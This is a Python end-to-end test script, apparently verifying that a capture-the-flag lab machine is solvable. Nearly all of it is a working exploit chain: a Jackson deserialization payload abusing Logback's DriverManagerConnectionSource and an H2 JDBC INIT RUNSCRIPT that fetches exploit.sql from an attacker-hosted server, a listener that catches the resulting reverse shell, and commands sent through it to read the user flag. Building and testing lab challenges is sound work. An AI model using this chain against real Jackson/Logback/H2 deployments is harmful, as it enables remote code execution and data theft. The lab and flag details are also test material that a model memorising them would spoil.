from __future__ import annotations

import json
import os
import re
import socket
import threading
import time
import urllib.parse
import urllib.request
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer

TARGET = os.environ.get("TIME_TARGET", "time-target")
EXPECTED_USER_FLAG = os.environ["TIME_USER_FLAG"]
FLAG_PATTERN = re.compile(r"TTP\{[a-z2-7]{16}\}")
PAYLOAD_REQUESTS: list[str] = []


class PayloadHandler(SimpleHTTPRequestHandler):
    def log_message(self, format: str, *args: object) -> None:
        PAYLOAD_REQUESTS.append(format % args)


def start_payload_server() -> ThreadingHTTPServer:
    server = ThreadingHTTPServer(("0.0.0.0", 8000), PayloadHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server


def submit_payload(result: dict) -> None:
    jdbc_url = (
        "jdbc:h2:mem:;TRACE_LEVEL_SYSTEM_OUT=3;"
        "INIT=RUNSCRIPT FROM 'http://time-attacker:8000/exploit.sql'"
    )
    payload = json.dumps([
        "ch.qos.logback.core.db.DriverManagerConnectionSource",
        {"url": jdbc_url},
    ])
    body = urllib.parse.urlencode({"data": payload, "mode": "2"}).encode()
    request = urllib.request.Request(
        f"http://{TARGET}/",
        data=body,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(request, timeout=55) as response:
            result["status"] = response.status
            result["body"] = response.read().decode("utf-8", "replace")
    except Exception as exc:
        result["error"] = repr(exc)


def main() -> None:
    if not FLAG_PATTERN.fullmatch(EXPECTED_USER_FLAG):
        raise SystemExit("invalid expected User Flag supplied to E2E")

    server = start_payload_server()
    listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    listener.bind(("0.0.0.0", 4443))
    listener.listen(1)
    listener.settimeout(55)

    response: dict = {}
    submitter = threading.Thread(target=submit_payload, args=(response,), daemon=True)
    submitter.start()

    try:
        connection, _address = listener.accept()
    except socket.timeout:
        submitter.join(timeout=2)
        server.shutdown()
        server.server_close()
        listener.close()
        print(f"Payload server requests: {PAYLOAD_REQUESTS!r}")
        raise SystemExit(f"Jackson/H2 execution did not open the callback: {response!r}")

    output = bytearray()
    connection.settimeout(0.4)
    command = (
        "id; "
        "cat /home/pericles/user.txt; "
        "test -w /var/www/html; echo webroot_writable=$?; "
        "exit\n"
    ).encode()
    try:
        time.sleep(0.2)
        connection.sendall(command)
        deadline = time.monotonic() + 12
        while time.monotonic() < deadline:
            try:
                chunk = connection.recv(4096)
            except socket.timeout:
                continue
            if not chunk:
                break
            output.extend(chunk)
            text = output.decode("utf-8", "replace")
            if EXPECTED_USER_FLAG in text and "uid=1000(pericles)" in text:
                if "webroot_writable=1" in text:
                    break
    finally:
        connection.close()
        listener.close()
        server.shutdown()
        server.server_close()

    submitter.join(timeout=10)
    text = output.decode("utf-8", "replace")
    required = {
        "pericles execution identity": "uid=1000(pericles)" in text,
        "exact User Flag": EXPECTED_USER_FLAG in text,
        "webroot remains non-writable": "webroot_writable=1" in text,
        "HTTP validation request completed": response.get("status") == 200,
        "remote SQL script was fetched": any("GET /exploit.sql" in line for line in PAYLOAD_REQUESTS),
    }
    failed = [name for name, passed in required.items() if not passed]
    if failed:
        print("Reverse-shell output:")
        print(text[-6000:])
        print(f"HTTP result: {response!r}")
        print(f"Payload server requests: {PAYLOAD_REQUESTS!r}")
        raise SystemExit("Web E2E failed: " + ", ".join(failed))

    print("PASS: real Jackson/Logback/H2 path reached pericles through PHP -> JRuby.")
    print("PASS: the second Jackson serialization triggered the Logback getter side effect.")
    print("PASS: the remote SQL script was fetched and the User Flag matches the release Manifest.")
    print("PASS: the webroot is not writable by the resulting pericles process.")


if __name__ == "__main__":
    main()
